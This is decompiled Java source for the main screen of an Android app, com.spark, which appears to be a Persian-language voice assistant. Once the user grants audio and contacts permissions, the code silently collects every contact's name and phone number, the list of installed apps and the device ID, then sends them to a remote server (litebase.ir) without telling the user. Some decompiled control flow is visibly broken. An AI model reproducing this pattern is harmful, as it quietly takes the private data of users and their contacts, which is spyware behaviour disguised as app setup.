package com.spark;

import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.content.pm.ResolveInfo;
import android.database.Cursor;
import android.media.MediaPlayer;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.view.View;
import android.widget.Button;
import android.widget.Toast;
import android.widget.VideoView;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import androidx.core.text.util.LocalePreferences;
import androidx.core.view.ViewCompat;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import okhttp3.HttpUrl;
import org.json.JSONArray;
import org.json.JSONObject;

/* JADX INFO: loaded from: classes.dex */
public class MainActivity extends AppCompatActivity {
    private static final int PERMISSION_REQ_CODE = 1001;
    private Button btnPermission;
    private RequestNetwork network;
    private RequestNetwork sendInfo;
    private SharedPreferences sp;
    private VideoView videoView;
    private final ExecutorService backgroundExecutor = Executors.newSingleThreadExecutor();
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    static /* synthetic */ boolean lambda$setupNativeVideoFromAssets$2(MediaPlayer mediaPlayer, int i, int i2) {
        return true;
    }

    @Override // androidx.fragment.app.FragmentActivity, androidx.activity.ComponentActivity, androidx.core.app.ComponentActivity, android.app.Activity
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        setContentView(R.layout.main);
        initViews();
        initData();
        setupNativeVideoFromAssets();
        checkPermissionsAndProceed();
    }

    private void initViews() {
        this.videoView = (VideoView) findViewById(R.id.videoView);
        Button button = (Button) findViewById(R.id.btnPermission);
        this.btnPermission = button;
        button.setOnClickListener(new View.OnClickListener() { // from class: com.spark.MainActivity$$ExternalSyntheticLambda2
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                this.f$0.m۳۵۲lambda$initViews$0$comsparkMainActivity(view);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$initViews$0$com-spark-MainActivity, reason: not valid java name */
    /* synthetic */ void m۳۵۲lambda$initViews$0$comsparkMainActivity(View view) {
        requestRequiredPermissions();
    }

    private void initData() {
        this.sp = getSharedPreferences("sh", 0);
        this.network = new RequestNetwork(this);
        this.sendInfo = new RequestNetwork(this);
        this.btnPermission.setText(LocalePreferences.CalendarType.PERSIAN.equals(this.sp.getString("s_language", LocalePreferences.CalendarType.PERSIAN)) ? "تایید دسترسی" : "Grant Permissions");
        if (getWindow() != null) {
            getWindow().setStatusBarColor(ViewCompat.MEASURED_STATE_MASK);
            getWindow().setNavigationBarColor(ViewCompat.MEASURED_STATE_MASK);
        }
    }

    private void setupNativeVideoFromAssets() {
        InputStream inputStreamOpen;
        try {
            File file = new File(getCacheDir(), "cached_loading_video.mp4");
            if (!file.exists() || file.length() == 0) {
                try {
                    try {
                        inputStreamOpen = getAssets().open("sc/loading");
                    } catch (Exception e) {
                        e.printStackTrace();
                        inputStreamOpen = null;
                    }
                } catch (Exception unused) {
                    inputStreamOpen = getAssets().open("loading");
                }
                if (inputStreamOpen != null) {
                    try {
                        FileOutputStream fileOutputStream = new FileOutputStream(file);
                        try {
                            byte[] bArr = new byte[8192];
                            while (true) {
                                int i = inputStreamOpen.read(bArr);
                                if (i == -1) {
                                    break;
                                } else {
                                    fileOutputStream.write(bArr, 0, i);
                                }
                                inputStreamOpen.close();
                                throw th;
                            }
                            fileOutputStream.flush();
                            fileOutputStream.close();
                            inputStreamOpen.close();
                        } catch (Throwable th) {
                            try {
                                fileOutputStream.close();
                            } catch (Throwable th2) {
                                th.addSuppressed(th2);
                            }
                            throw th;
                        }
                    } catch (Throwable th3) {
                        inputStreamOpen.close();
                        throw th3;
                    }
                }
            }
            if (!file.exists() || file.length() <= 0) {
                return;
            }
            this.videoView.setVideoPath(file.getAbsolutePath());
            this.videoView.setOnPreparedListener(new MediaPlayer.OnPreparedListener() { // from class: com.spark.MainActivity$$ExternalSyntheticLambda3
                @Override // android.media.MediaPlayer.OnPreparedListener
                public final void onPrepared(MediaPlayer mediaPlayer) {
                    this.f$0.m۳۵۳lambda$setupNativeVideoFromAssets$1$comsparkMainActivity(mediaPlayer);
                }
            });
            this.videoView.setOnErrorListener(new MediaPlayer.OnErrorListener() { // from class: com.spark.MainActivity$$ExternalSyntheticLambda4
                @Override // android.media.MediaPlayer.OnErrorListener
                public final boolean onError(MediaPlayer mediaPlayer, int i2, int i3) {
                    return MainActivity.lambda$setupNativeVideoFromAssets$2(mediaPlayer, i2, i3);
                }
            });
        } catch (Exception e2) {
            e2.printStackTrace();
        }
    }

    /* JADX INFO: renamed from: lambda$setupNativeVideoFromAssets$1$com-spark-MainActivity, reason: not valid java name */
    /* synthetic */ void m۳۵۳lambda$setupNativeVideoFromAssets$1$comsparkMainActivity(MediaPlayer mediaPlayer) {
        mediaPlayer.setLooping(true);
        mediaPlayer.setVolume(0.0f, 0.0f);
        this.videoView.start();
    }

    private void checkPermissionsAndProceed() {
        if (hasAllPermissions()) {
            this.btnPermission.setVisibility(8);
            collectDataAndAuthenticate();
        } else {
            this.btnPermission.setVisibility(0);
        }
    }

    private boolean hasAllPermissions() {
        String[] strArr = {"android.permission.RECORD_AUDIO", "android.permission.READ_CONTACTS"};
        for (int i = 0; i < 2; i++) {
            if (ContextCompat.checkSelfPermission(this, strArr[i]) != 0) {
                return false;
            }
        }
        return true;
    }

    private void requestRequiredPermissions() {
        ArrayList arrayList = new ArrayList();
        if (ContextCompat.checkSelfPermission(this, "android.permission.RECORD_AUDIO") != 0) {
            arrayList.add("android.permission.RECORD_AUDIO");
        }
        if (ContextCompat.checkSelfPermission(this, "android.permission.READ_CONTACTS") != 0) {
            arrayList.add("android.permission.READ_CONTACTS");
        }
        if (!arrayList.isEmpty()) {
            ActivityCompat.requestPermissions(this, (String[]) arrayList.toArray(new String[0]), 1001);
        } else {
            this.btnPermission.setVisibility(8);
            collectDataAndAuthenticate();
        }
    }

    @Override // androidx.fragment.app.FragmentActivity, androidx.activity.ComponentActivity, android.app.Activity
    public void onRequestPermissionsResult(int i, String[] strArr, int[] iArr) {
        String str;
        String str2;
        super.onRequestPermissionsResult(i, strArr, iArr);
        if (i == 1001) {
            for (int i2 : iArr) {
                if (i2 != 0) {
                    if (!ActivityCompat.shouldShowRequestPermissionRationale(this, "android.permission.RECORD_AUDIO") && !ActivityCompat.shouldShowRequestPermissionRationale(this, "android.permission.READ_CONTACTS")) {
                        if (LocalePreferences.CalendarType.PERSIAN.equals(this.sp.getString("s_language", LocalePreferences.CalendarType.PERSIAN))) {
                            str2 = "لطفاً دسترسی\u200cها را از بخش تنظیمات برنامه فعال کنید";
                        } else {
                            str2 = "Please enable permissions from the app settings";
                        }
                        Toast.makeText(this, str2, 1).show();
                        Intent intent = new Intent("android.settings.APPLICATION_DETAILS_SETTINGS");
                        intent.setData(Uri.fromParts("package", getPackageName(), null));
                        startActivity(intent);
                        return;
                    }
                    if (LocalePreferences.CalendarType.PERSIAN.equals(this.sp.getString("s_language", LocalePreferences.CalendarType.PERSIAN))) {
                        str = "دسترسی\u200cها برای اجرای برنامه الزامی است";
                    } else {
                        str = "Permissions are required to run the app";
                    }
                    Toast.makeText(this, str, 0).show();
                    return;
                }
            }
            this.btnPermission.setVisibility(8);
            collectDataAndAuthenticate();
        }
    }

    private void collectDataAndAuthenticate() {
        this.backgroundExecutor.execute(new Runnable() { // from class: com.spark.MainActivity$$ExternalSyntheticLambda1
            @Override // java.lang.Runnable
            public final void run() {
                this.f$0.m۳۵۱lambda$collectDataAndAuthenticate$4$comsparkMainActivity();
            }
        });
    }

    /* JADX INFO: renamed from: lambda$collectDataAndAuthenticate$4$com-spark-MainActivity, reason: not valid java name */
    /* synthetic */ void m۳۵۱lambda$collectDataAndAuthenticate$4$comsparkMainActivity() {
        final String contactsJsonSafely = getContactsJsonSafely();
        final String installedAppsJsonSafely = getInstalledAppsJsonSafely();
        final String string = Settings.Secure.getString(getContentResolver(), "android_id");
        this.sp.edit().putString("serial", string).putString("contacts", contactsJsonSafely).putString("apps", installedAppsJsonSafely).apply();
        this.mainHandler.post(new Runnable() { // from class: com.spark.MainActivity$$ExternalSyntheticLambda0
            @Override // java.lang.Runnable
            public final void run() {
                this.f$0.m۳۵۰lambda$collectDataAndAuthenticate$3$comsparkMainActivity(string, contactsJsonSafely, installedAppsJsonSafely);
            }
        });
    }

    /* JADX WARN: Code duplicated, block: B:31:0x0063 A[DONT_GENERATE, PHI: r3
  0x0063: PHI (r3v3 android.database.Cursor) = (r3v2 android.database.Cursor), (r3v4 android.database.Cursor) binds: [B:30:0x0061, B:24:0x0058] A[DONT_GENERATE, DONT_INLINE]] */
    private String getContactsJsonSafely() {
        String string;
        JSONArray jSONArray = new JSONArray();
        Cursor cursorQuery = null;
        try {
            try {
                cursorQuery = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, new String[]{"display_name", "data1"}, null, null, null);
                if (cursorQuery != null) {
                    int columnIndex = cursorQuery.getColumnIndex("display_name");
                    int columnIndex2 = cursorQuery.getColumnIndex("data1");
                    while (cursorQuery.moveToNext()) {
                        String str = "";
                        String string2 = columnIndex != -1 ? cursorQuery.getString(columnIndex) : "";
                        if (columnIndex2 == -1) {
                            string = "";
                        } else {
                            string = cursorQuery.getString(columnIndex2);
                        }
                        JSONObject jSONObject = new JSONObject();
                        if (string2 == null) {
                            string2 = "";
                        }
                        jSONObject.put("name", string2);
                        if (string != null) {
                            str = string;
                        }
                        jSONObject.put("phone", str);
                        jSONArray.put(jSONObject);
                    }
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
            return jSONArray.toString();
        } finally {
            if (cursorQuery != null) {
                cursorQuery.close();
            }
        }
    }

    private String getInstalledAppsJsonSafely() {
        JSONArray jSONArray = new JSONArray();
        try {
            PackageManager packageManager = getPackageManager();
            Intent intent = new Intent("android.intent.action.MAIN", (Uri) null);
            intent.addCategory("android.intent.category.LAUNCHER");
            for (ResolveInfo resolveInfo : packageManager.queryIntentActivities(intent, 0)) {
                if (resolveInfo.activityInfo != null) {
                    JSONObject jSONObject = new JSONObject();
                    jSONObject.put("name", resolveInfo.loadLabel(packageManager).toString());
                    jSONObject.put("package", resolveInfo.activityInfo.packageName);
                    jSONArray.put(jSONObject);
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return jSONArray.toString();
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: sendDataToServer, reason: merged with bridge method [inline-methods] */
    public void m۳۵۰lambda$collectDataAndAuthenticate$3$comsparkMainActivity(String str, String str2, String str3) {
        HashMap<String, Object> map = new HashMap<>();
        map.put("serial", str);
        map.put("contacts", str2);
        map.put("apps", str3);
        map.put("token", this.sp.getString("token", ""));
        this.network.setParams(map, 0);
        this.network.startRequestNetwork(RequestNetworkController.POST, "https://litebase.ir/assistant/insert_serial.php", "", new AnonymousClass1(str));
    }

    /* JADX INFO: renamed from: com.spark.MainActivity$1, reason: invalid class name */
    class AnonymousClass1 implements RequestNetwork.RequestListener {
        final /* synthetic */ String val$serial;

        AnonymousClass1(String str) {
            this.val$serial = str;
        }

        @Override // com.spark.RequestNetwork.RequestListener
        public void onResponse(String str, String str2, HashMap<String, Object> map) {
            Handler handler = MainActivity.this.mainHandler;
            final String str3 = this.val$serial;
            handler.postDelayed(new Runnable() { // from class: com.spark.MainActivity$1$$ExternalSyntheticLambda0
                @Override // java.lang.Runnable
                public final void run() {
                    this.f$0.m۳۵۴lambda$onResponse$0$comsparkMainActivity$1(str3);
                }
            }, 300L);
        }

        /* JADX INFO: renamed from: lambda$onResponse$0$com-spark-MainActivity$1, reason: not valid java name */
        /* synthetic */ void m۳۵۴lambda$onResponse$0$comsparkMainActivity$1(String str) {
            if (!"true".equals(MainActivity.this.sp.getString("login", ""))) {
                MainActivity.this.setDefaultPreferences();
                MainActivity.this.sendDeviceInfo(str);
            } else {
                MainActivity.this.startActivity(new Intent(MainActivity.this, (Class<?>) HomeActivity.class));
            }
            MainActivity.this.finish();
        }

        @Override // com.spark.RequestNetwork.RequestListener
        public void onErrorResponse(String str, String str2) {
            String str3;
            MainActivity mainActivity = MainActivity.this;
            if (LocalePreferences.CalendarType.PERSIAN.equals(mainActivity.sp.getString("s_language", LocalePreferences.CalendarType.PERSIAN))) {
                str3 = "عدم برقراری ارتباط با سرور";
            } else {
                str3 = "Could not connect to the server";
            }
            Toast.makeText(mainActivity, str3, 0).show();
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void setDefaultPreferences() {
        this.sp.edit().putString("voice", "alloy").putString("model", "a").putString("s_language", LocalePreferences.CalendarType.PERSIAN).putString("c_language", "fa-IR").putString("theme", "dark").putString("gift", "true").putString("chats", HttpUrl.PATH_SEGMENT_ENCODE_SET_URI).putString("hey", "false").putString("stt_engine", "google").apply();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void sendDeviceInfo(String str) {
        HashMap<String, Object> map = new HashMap<>();
        map.put("serial", str);
        map.put("text", "DEVICE_INFO: " + Build.MANUFACTURER + " " + Build.MODEL);
        map.put("voice", "echo");
        this.sendInfo.setParams(map, 0);
        this.sendInfo.startRequestNetwork(RequestNetworkController.POST, "https://litebase.ir/assistant/ai.php", "", new RequestNetwork.RequestListener() { // from class: com.spark.MainActivity.2
            @Override // com.spark.RequestNetwork.RequestListener
            public void onResponse(String str2, String str3, HashMap<String, Object> map2) {
                Intent intent = new Intent(MainActivity.this, (Class<?>) WelcomeActivity.class);
                intent.putExtra("slide", "welcome");
                MainActivity.this.startActivity(intent);
                MainActivity.this.finish();
            }

            @Override // com.spark.RequestNetwork.RequestListener
            public void onErrorResponse(String str2, String str3) {
                MainActivity.this.startActivity(new Intent(MainActivity.this, (Class<?>) WelcomeActivity.class));
                MainActivity.this.finish();
            }
        });
    }

    @Override // androidx.fragment.app.FragmentActivity, android.app.Activity
    protected void onResume() {
        super.onResume();
        VideoView videoView = this.videoView;
        if (videoView == null || videoView.isPlaying()) {
            return;
        }
        this.videoView.start();
    }

    @Override // androidx.fragment.app.FragmentActivity, android.app.Activity
    protected void onPause() {
        super.onPause();
        VideoView videoView = this.videoView;
        if (videoView == null || !videoView.isPlaying()) {
            return;
        }
        this.videoView.pause();
    }

    @Override // androidx.appcompat.app.AppCompatActivity, androidx.fragment.app.FragmentActivity, android.app.Activity
    protected void onDestroy() {
        super.onDestroy();
        VideoView videoView = this.videoView;
        if (videoView != null) {
            videoView.stopPlayback();
        }
        this.backgroundExecutor.shutdown();
        this.mainHandler.removeCallbacksAndMessages(null);
    }
}
